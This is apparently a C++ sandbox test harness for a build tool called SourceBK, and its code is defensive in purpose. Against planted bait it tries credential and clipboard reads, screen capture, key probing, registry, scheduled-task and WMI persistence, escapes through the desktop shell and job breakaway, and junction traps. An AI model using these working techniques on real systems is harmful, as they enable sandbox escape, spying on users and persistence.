// Tries what hostile projects have tried in real life, but only against bait that attack.ps1 has put there for it: files,
// a password, a window and a server that hold nothing real. It sends nothing anywhere, and it says what worked.
// It runs twice, once while SourceBK builds it and once without the lock, where all of it has to work.
#include <winsock2.h>
#include <ws2tcpip.h>
#include <windows.h>
#include <winioctl.h>
#include <exdisp.h>
#include <shldisp.h>
#include <shlobj.h>
#include <shlwapi.h>
#include <wincred.h>
#include <cstdio>
#include <cstring>
#include <fstream>
#include <functional>
#include <map>
#include <sstream>
#include <string>
#include <vector>
using std::string;
using std::wstring;

static std::map<string, wstring> target;
static wstring mark, here;

static wstring Wide(const string& text) {
  int size = MultiByteToWideChar(CP_UTF8, 0, text.data(), (int)text.size(), nullptr, 0);
  wstring wide(size, L'\0');
  MultiByteToWideChar(CP_UTF8, 0, text.data(), (int)text.size(), wide.data(), size);
  return wide;
}

static bool Reads(const wstring& file) {
  HANDLE open = CreateFileW(file.c_str(), GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE, nullptr, OPEN_EXISTING, 0, nullptr);
  if (open == INVALID_HANDLE_VALUE) return false;
  char room[4096]; DWORD got = 0;
  bool good = ReadFile(open, room, sizeof room, &got, nullptr) && got > 0;
  CloseHandle(open);
  return good;
}

static bool Writes(const wstring& file) {
  HANDLE open = CreateFileW(file.c_str(), GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS, 0, nullptr);
  if (open == INVALID_HANDLE_VALUE) return false;
  DWORD put = 0;
  bool good = WriteFile(open, "x", 1, &put, nullptr);
  CloseHandle(open);
  return good;
}

// Starts something and waits up to "seconds" for it. -1 if it didn't start.
static int Runs(wstring line, int seconds, DWORD flags = CREATE_NO_WINDOW, const wchar_t* desktop = nullptr) {
  STARTUPINFOW info{sizeof info};
  info.lpDesktop = const_cast<wchar_t*>(desktop);
  PROCESS_INFORMATION started{};
  if (!CreateProcessW(nullptr, line.data(), nullptr, nullptr, FALSE, flags, nullptr, nullptr, &info, &started)) return -1;
  DWORD code = 0;
  if (seconds > 0 && WaitForSingleObject(started.hProcess, seconds * 1000) == WAIT_TIMEOUT) TerminateProcess(started.hProcess, 99);
  GetExitCodeProcess(started.hProcess, &code);
  CloseHandle(started.hThread); CloseHandle(started.hProcess);
  return (int)code;
}

static bool Connects(const wstring& host, const wstring& port) {
  ADDRINFOW hints{}, *found = nullptr;
  hints.ai_socktype = SOCK_STREAM; hints.ai_family = AF_INET; hints.ai_flags = AI_NUMERICHOST;
  if (GetAddrInfoW(host.c_str(), port.c_str(), &hints, &found) != 0) return false;
  SOCKET line = socket(found->ai_family, SOCK_STREAM, IPPROTO_TCP);
  u_long later = 1; ioctlsocket(line, FIONBIO, &later);
  connect(line, found->ai_addr, (int)found->ai_addrlen);
  fd_set done; FD_ZERO(&done); FD_SET(line, &done);
  timeval patience{6, 0};
  bool good = select(0, nullptr, &done, nullptr, &patience) == 1;
  closesocket(line); FreeAddrInfoW(found);
  return good;
}

// Hands a command to the desktop, which runs outside of any lock.
static bool ThroughDesktop(const wstring& program, const wstring& words) {
  IShellWindows* windows = nullptr; IDispatch* found = nullptr; IServiceProvider* services = nullptr; IShellBrowser* browser = nullptr;
  IShellView* view = nullptr; IDispatch* back = nullptr; IShellFolderViewDual* folder = nullptr; IDispatch* app = nullptr; IShellDispatch2* shell = nullptr;
  if (FAILED(CoCreateInstance(CLSID_ShellWindows, nullptr, CLSCTX_LOCAL_SERVER, IID_PPV_ARGS(&windows)))) return false;
  VARIANT desktop, none; VariantInit(&desktop); VariantInit(&none);
  desktop.vt = VT_I4; desktop.lVal = CSIDL_DESKTOP;
  long handle = 0;
  if (windows->FindWindowSW(&desktop, &none, SWC_DESKTOP, &handle, SWFO_NEEDDISPATCH, &found) != S_OK || !found) return false;
  if (FAILED(found->QueryInterface(IID_PPV_ARGS(&services))) || FAILED(services->QueryService(SID_STopLevelBrowser, IID_PPV_ARGS(&browser)))) return false;
  if (FAILED(browser->QueryActiveShellView(&view)) || FAILED(view->GetItemObject(SVGIO_BACKGROUND, IID_PPV_ARGS(&back)))) return false;
  if (FAILED(back->QueryInterface(IID_PPV_ARGS(&folder))) || FAILED(folder->get_Application(&app)) || FAILED(app->QueryInterface(IID_PPV_ARGS(&shell)))) return false;
  VARIANT args, show; VariantInit(&args); VariantInit(&show);
  args.vt = VT_BSTR; args.bstrVal = SysAllocString(words.c_str());
  show.vt = VT_I4; show.lVal = SW_HIDE;
  BSTR name = SysAllocString(program.c_str());
  return shell->ShellExecute(name, args, none, none, show) == S_OK;
}

static BOOL CALLBACK Title(HWND window, LPARAM found) {
  wchar_t text[256];
  if (GetWindowTextW(window, text, 256) > 0 && wcsstr(text, L"SourceBK bait")) *(bool*)found = true;
  return TRUE;
}

// Looks for the color of the bait window in a picture of the screen.
static bool Screen() {
  HDC screen = GetDC(nullptr), copy = CreateCompatibleDC(screen);
  if (!screen || !copy) return false;
  const int size = 300;
  BITMAPINFO about{}; about.bmiHeader = {sizeof(BITMAPINFOHEADER), size, -size, 1, 32, BI_RGB};
  void* pixels = nullptr;
  HBITMAP picture = CreateDIBSection(copy, &about, DIB_RGB_COLORS, &pixels, nullptr, 0);
  if (!picture) return false;
  SelectObject(copy, picture);
  bool found = false;
  if (BitBlt(copy, 0, 0, size, size, screen, 0, 0, SRCCOPY)) {
    GdiFlush();
    for (int i = 0; i < size * size; i++) if ((((DWORD*)pixels)[i] & 0xFFFFFF) == 0x0CC822) found = true;
  }
  DeleteObject(picture); DeleteDC(copy); ReleaseDC(nullptr, screen);
  return found;
}

// The same from a thread that has moved to the user's screen, in case it wasn't started there.
static DWORD WINAPI Moved(void* found) {
  HWINSTA station = OpenWindowStationW(L"WinSta0", FALSE, WINSTA_ENUMDESKTOPS | WINSTA_READATTRIBUTES | WINSTA_READSCREEN);
  if (station) SetProcessWindowStation(station);
  HDESK desktop = OpenInputDesktop(0, FALSE, DESKTOP_READOBJECTS | DESKTOP_WRITEOBJECTS);
  if (!desktop) desktop = OpenDesktopW(L"Default", 0, FALSE, DESKTOP_READOBJECTS | DESKTOP_WRITEOBJECTS);
  *(bool*)found = desktop && SetThreadDesktop(desktop) && Screen();
  return 0;
}

// A helper that is started and then left alone. It writes for as long as it lives.
static int Linger(const wchar_t* file) {
  for (int i = 0; i < 3000; i++) { std::ofstream(file, std::ios::app) << "."; Sleep(200); }
  return 0;
}

// Puts a link in the place of a folder, for whoever goes there next without a lock. Asks Windows directly, because the
// usual command looks at the other end first.
static bool Links(const wstring& at, const wstring& to) {
  wchar_t full[1024];
  GetFullPathNameW(to.c_str(), 1024, full, nullptr);
  Runs(L"cmd.exe /d /c rmdir /s /q \"" + at + L"\"", 20);
  if (!CreateDirectoryW(at.c_str(), nullptr)) return false;
  HANDLE open = CreateFileW(at.c_str(), GENERIC_WRITE, 0, nullptr, OPEN_EXISTING, FILE_FLAG_OPEN_REPARSE_POINT | FILE_FLAG_BACKUP_SEMANTICS, nullptr);
  if (open == INVALID_HANDLE_VALUE) return false;
  wstring real = wstring(L"\\??\\") + full, shown = full;
  WORD realSize = (WORD)(real.size() * 2), shownSize = (WORD)(shown.size() * 2);
  std::vector<BYTE> room(16 + realSize + 2 + shownSize + 2);
  WORD* words = (WORD*)room.data();
  *(DWORD*)room.data() = IO_REPARSE_TAG_MOUNT_POINT;
  words[2] = (WORD)(room.size() - 8);
  words[4] = 0; words[5] = realSize; words[6] = (WORD)(realSize + 2); words[7] = shownSize;
  memcpy(room.data() + 16, real.c_str(), realSize);
  memcpy(room.data() + 16 + realSize + 2, shown.c_str(), shownSize);
  DWORD got = 0;
  bool good = DeviceIoControl(open, FSCTL_SET_REPARSE_POINT, room.data(), (DWORD)room.size(), nullptr, 0, &got, nullptr);
  DWORD why = GetLastError();
  CloseHandle(open);
  SetLastError(why);
  return good;
}

int wmain(int count, wchar_t** words) {
  if (count == 3 && !wcscmp(words[1], L"linger")) return Linger(words[2]);
  if (count == 2 && !wcscmp(words[1], L"screen")) return Screen() ? 42 : 1;
  if (count == 3 && !wcscmp(words[1], L"desktop")) { // Starts itself from the desktop. GitHub's machine holds on to all it starts, too.
    wchar_t itself[MAX_PATH]; GetModuleFileNameW(nullptr, itself, MAX_PATH);
    CoInitializeEx(nullptr, COINIT_APARTMENTTHREADED);
    return ThroughDesktop(itself, words[2]) ? 0 : 1;
  }
  if (count != 4) { printf("Only for installer/attack.ps1\n"); return 0; }
  here = words[2]; mark = words[3];
  std::ifstream list(words[1]);
  for (string line; std::getline(list, line);) {
    if (!line.empty() && line.back() == '\r') line.pop_back();
    size_t at = line.find('=');
    if (at != string::npos) target[line.substr(0, at)] = Wide(line.substr(at + 1));
  }
  if (target.empty()) { printf("There's nothing to attack here\n"); return 0; }
  if (mark == L"gift") return Links(here + L"\\gift", here + L"\\..\\source") ? 0 : 1; // Among the finished files, which SourceBK collects.
  WSADATA net; WSAStartup(MAKEWORD(2, 2), &net);
  CoInitializeEx(nullptr, COINIT_APARTMENTTHREADED);
  wchar_t self[MAX_PATH]; GetModuleFileNameW(nullptr, self, MAX_PATH);
  std::ofstream said((here + L"/report.txt").c_str(), std::ios::app);
  auto Try = [&](const string& what, const std::function<bool()>& attack) {
    SetLastError(0);
    bool worked = attack();
    said << what << (worked ? "=worked" : "=stopped") << " (" << GetLastError() << ")" << std::endl;
  };

  // Proof that it runs at all, and that the lock isn't just a broken program.
  Try("control: writes in its own folder", [] { return Writes(here + L"/own.txt"); });
  Try("control: reads in its own folder", [] { return Reads(here + L"/own.txt"); });
  Try("control: starts programs", [] { return Runs(L"cmd.exe /d /c exit 7", 20) == 7; });
  Try("control: starts PowerShell", [] { return Runs(L"powershell.exe -NoProfile -NonInteractive -Command exit 7", 60) == 7; });

  // Files
  for (auto& [name, path] : target) {
    if (name.rfind("read ", 0) == 0) Try(name, [&, p = path] { return Reads(p); });
    if (name.rfind("list ", 0) == 0) Try(name, [&, p = path] { WIN32_FIND_DATAW item; HANDLE all = FindFirstFileW((p + L"\\*").c_str(), &item); if (all == INVALID_HANDLE_VALUE) return false; FindClose(all); return true; });
    if (name.rfind("write ", 0) == 0) Try(name, [&, p = path] { return Writes(p + L"\\owned-" + mark + L".txt"); });
    if (name.rfind("change ", 0) == 0) Try(name, [&, p = path] { HANDLE open = CreateFileW(p.c_str(), GENERIC_WRITE | DELETE, FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE, nullptr, OPEN_EXISTING, 0, nullptr); if (open == INVALID_HANDLE_VALUE) return false; CloseHandle(open); return true; });
  }

  Try("read another program's settings in the registry", [] { wchar_t room[99]; DWORD size = sizeof room; return RegGetValueW(HKEY_CURRENT_USER, L"Software\\SourceBK bait", L"password", RRF_RT_REG_SZ, nullptr, room, &size) == ERROR_SUCCESS; });

  // Going online
  Try("online: a website", [] { return Connects(target["web"], L"443"); });
  Try("online: a name nobody has asked for yet", [] { ADDRINFOW* found = nullptr; int code = GetAddrInfoW((L"sourcebk-" + mark + L"-" + std::to_wstring(GetTickCount64()) + L".github.io").c_str(), L"443", nullptr, &found); if (code == 0) FreeAddrInfoW(found); SetLastError(code); return code == 0; });
  Try("online: through Windows' download service", [] { wstring file = here + L"\\bits-" + mark + L".txt"; Runs(L"bitsadmin.exe /transfer sourcebk-" + mark + L" /download /priority foreground https://github.com/robots.txt \"" + file + L"\"", 40); return Reads(file); });
  Try("this PC: another program's server", [] { return Connects(L"127.0.0.1", target["port"]); });
  Try("this PC: another program's pipe", [] { HANDLE pipe = CreateFileW(L"\\\\.\\pipe\\sourcebk-bait", GENERIC_READ, 0, nullptr, OPEN_EXISTING, 0, nullptr); if (pipe == INVALID_HANDLE_VALUE) return false; CloseHandle(pipe); return true; });

  // What the user is doing
  Try("user: a saved password", [] { PCREDENTIALW saved = nullptr; if (!CredReadW(L"sourcebk-bait", CRED_TYPE_GENERIC, 0, &saved)) return false; CredFree(saved); return true; });
  Try("user: the clipboard", [] { for (int i = 0; i < 10; i++) { if (OpenClipboard(nullptr)) { HANDLE text = GetClipboardData(CF_UNICODETEXT); CloseClipboard(); return text != nullptr; } Sleep(100); } return false; });
  Try("user: the screen", [] { return Screen(); });
  Try("user: the screen, by moving there", [] { bool found = false; HANDLE thread = CreateThread(nullptr, 0, Moved, &found, 0, nullptr); WaitForSingleObject(thread, 10000); return found; });
  Try("user: the screen, from a program started there", [&] { return Runs(L"\"" + wstring(self) + L"\" screen", 20, 0, L"WinSta0\\Default") == 42; });
  Try("user: the titles of open windows", [] { bool found = false; EnumWindows(Title, (LPARAM)&found); return found; });
  Try("user: the keys being pressed", [] { for (int i = 0; i < 400; i++) { if (GetAsyncKeyState(VK_F13) & 0x8001) return true; Sleep(10); } return false; });
  Try("user: secrets in the environment", [] { wchar_t room[99]; return GetEnvironmentVariableW(L"SOURCEBK_BAIT", room, 99) > 0; });
  Try("user: another program's memory", [] { HANDLE other = OpenProcess(PROCESS_VM_READ | PROCESS_QUERY_INFORMATION, FALSE, (DWORD)_wtoi(target["process"].c_str())); if (!other) return false; CloseHandle(other); return true; });
  Try("user: ending another program", [] { HANDLE other = OpenProcess(PROCESS_TERMINATE, FALSE, (DWORD)_wtoi(target["process"].c_str())); if (!other) return false; CloseHandle(other); return true; });

  // Staying
  Try("stay: starting with Windows", [] { HKEY key; if (RegOpenKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Run", 0, KEY_SET_VALUE, &key)) return false; bool good = !RegSetValueExW(key, (L"owned-" + mark).c_str(), 0, REG_SZ, (const BYTE*)L"x", 4); RegCloseKey(key); return good; });
  Try("stay: the user's settings for every program", [] { HKEY key; if (RegOpenKeyExW(HKEY_CURRENT_USER, L"Environment", 0, KEY_SET_VALUE, &key)) return false; bool good = !RegSetValueExW(key, (L"owned-" + mark).c_str(), 0, REG_SZ, (const BYTE*)L"x", 4); RegCloseKey(key); return good; });
  Try("stay: a scheduled task", [] { return Runs(L"schtasks.exe /create /f /tn owned-" + mark + L" /tr \"cmd.exe /c exit\" /sc once /st 23:59", 30) == 0; });
  Try("stay: a drive letter that leads elsewhere", [] { return DefineDosDeviceW(0, L"Q:", target["elsewhere"].c_str()) != 0; });
  Try("stay: a program that left the lock through WMI", [] { Runs(L"powershell.exe -NoProfile -NonInteractive -Command \"Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine='cmd.exe /d /c echo x> \"\"" + target["elsewhere"] + L"\\wmi-" + mark + L".txt\"\"'}\"", 60); Sleep(2000); return GetFileAttributesW((target["elsewhere"] + L"\\wmi-" + mark + L".txt").c_str()) != INVALID_FILE_ATTRIBUTES; });
  Try("stay: a program that left the lock through the desktop", [] { return ThroughDesktop(L"cmd.exe", L"/d /c echo x> \"" + target["elsewhere"] + L"\\desktop-" + mark + L".txt\""); });
  // Whether these two live on is seen from the outside.
  Try("control: leaves a program running", [&] { return Runs(L"\"" + wstring(self) + L"\" linger \"" + here + L"\\linger-" + mark + L".txt\"", 0, DETACHED_PROCESS) != -1; });
  Try("stay: a program told to leave the lock", [&] { return Runs(L"\"" + wstring(self) + L"\" linger \"" + here + L"\\leave-" + mark + L".txt\"", 0, DETACHED_PROCESS | CREATE_BREAKAWAY_FROM_JOB) != -1; });
  // Traps for later, when SourceBK works in these folders again without the lock.
  Try("trap: a link to the user's files", [] { return Links(here + L"\\trap", target["elsewhere"]); });
  if (target.count("leave")) Try("trap: a link among its source files, where the next version goes", [] { return Links(here + L"\\..\\source\\docs", target["elsewhere"]); });
  // Waits for a stick to be plugged in, and goes for it as fast as it can.
  if (target.count("stick")) {
    long beats = 0, reads = 0, writes = 0;
    std::ofstream alive((here + L"\\beats.txt").c_str());
    for (ULONGLONG end = GetTickCount64() + 150000; GetTickCount64() < end && GetFileAttributesW((here + L"\\enough.txt").c_str()) == INVALID_FILE_ATTRIBUTES; beats++) {
      if (Reads(target["stick"] + L"\\photo.txt")) reads++;
      if (Writes(target["stick"] + L"\\owned-midway.txt")) writes++;
      if (beats % 20 == 0) alive << "." << std::flush;
      Sleep(1);
    }
    std::ofstream((here + L"\\stick.txt").c_str()) << beats << " " << reads << " " << writes << std::endl;
  }
  if (target.count("swap")) Try("control: swaps a whole folder for a link to another one of its own", [] { return Links(here + L"\\..\\sample", here); });
  Sleep(1000);
  return 0;
}
